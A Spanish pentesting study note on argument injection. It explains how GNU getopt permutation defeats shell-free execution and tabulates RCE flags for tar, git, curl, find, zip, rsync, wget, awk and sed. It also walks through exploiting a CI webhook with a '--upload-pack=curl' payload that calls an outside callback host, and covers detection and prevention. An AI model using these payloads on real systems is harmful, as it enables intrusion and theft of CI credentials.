---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Command-Injection
Descripción: "El atacante no controla el comando sino uno de sus argumentos: inyectar opciones convierte un binario inocente en lectura, escritura o RCE"
Fecha de actualización: 2026-12-11
Nota previa: "[[10 - Arsenal de herramientas para Command Injection]]"
Nota siguiente: "[[12 - Command injection en Windows]]"
Area: "[[Command Injection.base|Command Injection]]"
---

Todo el módulo asume que controlas el comando o puedes encadenar el tuyo con [[02 - Operadores de inyección de comandos|operadores]] (`;`, `|`, `&&`). La `argument injection` es el caso en que **no** controlas el comando ni puedes inyectar operadores —porque la app ejecuta el binario sin shell, o filtra los metacaracteres—, pero sí controlas **uno de los argumentos**. <mark style="background: #ADCCFFA6;">Inyectando opciones (`-flags`) cambias el comportamiento del binario hasta convertirlo en lectura de ficheros, escritura o RCE</mark>. Es la "command injection de segunda generación", y HTB no la cubre: en bug bounty 2026 es de las más rentables porque sobrevive justo donde los desarrolladores creen estar a salvo.

# Por qué evade las defensas del módulo

Recuerda la [[09 - Prevención de Command Injection|prevención]]: ejecutar el binario **sin shell**, pasando los argumentos como array (`execve`), neutraliza la inyección de comandos clásica —`; whoami` se trata como un argumento literal—. <mark style="background: #FFB86CA6;">La argument injection rompe esa defensa</mark>: no necesita shell ni metacaracteres. Si la app hace

```python
subprocess.run(["git", "log", user_input], shell=False)   # "seguro" contra command injection
```

y `user_input` empieza por `-`, el binario `git` lo interpreta como una **opción**, no como un operando. La ejecución sin shell evitaba el `;`; no evita que metas un flag.

# El patrón: opciones que el binario no esperaba

La clave es que <mark style="background: #8000E1A6;">muchos binarios tienen flags que ejecutan código, leen o escriben ficheros</mark>. Si tu entrada se coloca antes del operando real (o es el operando) y empieza por `-`, puedes activarlos. Los clásicos:

| Binario | Flag inyectado | Efecto |
| - | - | - |
| `tar` | `--checkpoint=1 --checkpoint-action=exec=sh script` | RCE |
| `git` | `-c core.pager='sh -c ...'` · `--output=/path` · `--upload-pack` | RCE / escritura |
| `curl` | `-o /var/www/shell.php` · `-K archivo_config` | escritura / leer config |
| `find` | `-exec sh -c '...' \;` | RCE |
| `zip` | `archivo.zip fichero -T -TT 'sh -c ...'` (`-T` testea el zip recién creado, `-TT` = comando de test) | RCE |
| `rsync` | `-e 'sh -c ...'` | RCE |
| `wget` | `--use-askpass=script` · `-O /path` | RCE / escritura |
| `awk` | `-e 'BEGIN{system("id")}'` · `-f script` | RCE / leer ficheros |
| `sed` (GNU) | `-e '1e id'` · `s/re/x/e` (flag `e`) | RCE / leer ficheros |

Ejemplo concreto con `tar`, el más célebre —una app que comprime un fichero con nombre controlado:

```shell-session
$ tar czf archive.tar.gz --checkpoint=1 --checkpoint-action=exec=sh\ shell.sh *
```

Si controlas un argumento del `tar`, ese `--checkpoint-action=exec` ejecuta tu comando sin un solo metacarácter de shell.

# Por qué la posición del argumento casi nunca te salva

La objeción intuitiva del desarrollador es "pero la entrada del usuario va **al final**, después del subcomando y de todas mis opciones, así que no puede ser una opción". Es falso, y el motivo está en la biblioteca estándar de C.

<mark style="background: #ADCCFFA6;">El `getopt` de GNU **permuta** `argv`</mark>: recorre toda la lista de argumentos buscando opciones donde sea, y las reordena para dejar los operandos al final. No se detiene en el primer argumento que no empieza por `-`. Ese comportamiento solo se desactiva si el programa pone un `+` al principio de su *optstring* o si la variable de entorno `POSIXLY_CORRECT` está definida — <mark style="background: #FF5582A6;">dos cosas que casi ningún binario de uso común hace</mark>.

| Posición de tu entrada | ¿Se interpreta como opción? |
| - | - |
| Primer argumento | Sí |
| En medio, entre opciones y operandos | Sí |
| **Último argumento** | <mark style="background: #FFB86CA6;">Sí, por la permutación de `getopt`</mark> |
| Después de un `--` literal | No — es el único caso seguro |

De ahí que el `--` sea la defensa y no una mera buena práctica: es lo único que apaga el escaneo de opciones.

# Explotación de principio a fin: un webhook que clona repos

El caso realista más común. Una aplicación de CI recibe una URL de repositorio y la clona:

```python
# El desarrollador ya evitó la command injection clásica
url = request.json["repo_url"]
subprocess.run(["git", "clone", url, "/tmp/build"], shell=False, check=True)
```

**Paso 1 — confirmar que tu entrada se lee como opción.** Envía `--help` como `repo_url` y mira la respuesta o los logs:

```json
{"repo_url": "--help"}
```

<mark style="background: #FF5582A6;">Si la respuesta (o el error devuelto al usuario) contiene el texto de uso de `git clone`, está confirmado</mark>: tu valor llega a `argv` como opción. Ese error de la aplicación, que normalmente es ruido, aquí es el oráculo.

**Paso 2 — elegir el flag que ejecuta.** `git clone` acepta `--upload-pack`, que indica el programa a ejecutar en el otro extremo; con una ruta local, ese programa corre **en el host que clona**:

```json
{"repo_url": "--upload-pack=curl https://oast.pro/$(whoami) ;", "...": "..."}
```

**Paso 3 — confirmar fuera de banda.** Como la salida del `git` no se devuelve, el oráculo es el mismo que en la [[01 - Detección de Command Injection|detección ciega]]: una petición DNS o HTTP a tu `interactsh`. En cuanto llega la *callback*, tienes ejecución de comandos en el runner de CI.

**Paso 4 — valorar el impacto antes de escalar.** Un runner de CI suele tener <mark style="background: #FFB86CA6;">credenciales de registry, tokens de despliegue y acceso a la red interna</mark>, así que el hallazgo es crítico casi por definición. Documenta la *callback* y párate ahí: seguir hacia el token es, en muchos programas, fuera de alcance.

> [!example]+ El mismo patrón, otros binarios
> - Una función de "exportar a PDF" que invoca `wkhtmltopdf <url>` → inyectar `--read-args-from-stdin` o rutas locales (`file:///etc/passwd`) para leer ficheros.
> - Un conversor que llama a `convert <fichero>` (ImageMagick) → el prefijo de protocolo y las *delegate policies*.
> - Un backup que ejecuta `rsync <destino>` → `-e 'sh -c ...'`.
>
> La pregunta siempre es la misma: <mark style="background: #8000E1A6;">¿qué opción de este binario escribe, lee o ejecuta?</mark> Y la respuesta está en su propio `--help`, no en una lista de payloads.

# Detección

- **White-box**: localiza dónde se construye el `exec`/`subprocess`/`ProcessBuilder` y comprueba <mark style="background: #FF5582A6;">si la entrada del usuario puede acabar como un argumento que empieza por `-`</mark>, y si falta el separador `--`. Es rápido y definitivo.
- **Black-box**: en cualquier funcionalidad que pase tu entrada a un binario conocido (un nombre de fichero, un host, un repo), prueba valores que empiecen por `-` (`-h`, `--version`, `--output=...`) y observa si cambian el comportamiento o devuelven la ayuda del binario —síntoma inequívoco de que tu entrada se interpreta como opción—.

> [!important]+ `GTFOArgs`: el catálogo de la técnica
> Igual que [[10 - Arsenal de herramientas para Command Injection|`GTFOBins`]] cataloga binarios para escalar privilegios, <mark style="background: #FF5582A6;">`GTFOArgs` cataloga binarios explotables vía argument injection</mark> y qué flags usar en cada uno. Es la referencia para saber, dado el binario que ejecuta la app, qué opción inyectar para leer, escribir o ejecutar.

# Prevención

La defensa es distinta de la del resto del módulo. Parametrizar/escapar no aplica (no hay shell). Lo correcto:

- <mark style="background: #8000E1A6;">Usar el separador `--`</mark> (*end of options*) entre las opciones y los operandos: `git log -- <user_input>` hace que `git` trate la entrada como ruta, nunca como flag. Es la defensa nº1 y la más olvidada.
- Validar que la entrada **no empiece por `-`** (o anteponer `./` a las rutas).
- *Allowlist* de valores cuando el dominio es acotado.

> [!info]+ Fuentes
> - [GTFOArgs](https://gtfoargs.github.io/) — binarios explotables por argument injection.
> - [PayloadsAllTheThings — Argument/Parameter injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md)
> - [Sonar — Argument injection research](https://www.sonarsource.com/blog/) · [PortSwigger — OS command injection](https://portswigger.net/web-security/os-command-injection)

Con la argument injection se completa el sub-tema: desde la [[00 - Introducción a Command Injection|inyección clásica]] y su [[03 - Identificación de filtros y defensas|evasión de filtros]] hasta el vector que esquiva incluso la ejecución sin shell. Comparte raíz con la [[11 - Inyección en ORMs|inyección en ORMs]] de SQLi: la vulnerabilidad sobrevive donde la defensa "obvia" deja un hueco que nadie revisó.
